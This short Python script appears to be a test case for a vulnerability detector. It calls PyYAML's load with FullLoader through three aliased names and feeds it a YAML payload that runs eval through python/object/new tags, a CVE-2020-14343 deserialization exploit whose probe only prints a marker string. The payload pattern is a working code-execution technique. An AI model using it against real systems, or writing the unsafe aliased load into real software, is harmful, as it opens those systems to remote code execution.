import yaml

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

first_loader = yaml.load
second_loader = first_loader
third_loader = second_loader

print("CASE: alias_multihop_vulnerable")
print("PyYAML:", yaml.__version__)
result = third_loader(payload, Loader=yaml.FullLoader)
print("RUNTIME_REACHED: three-hop callable alias -> yaml.load")
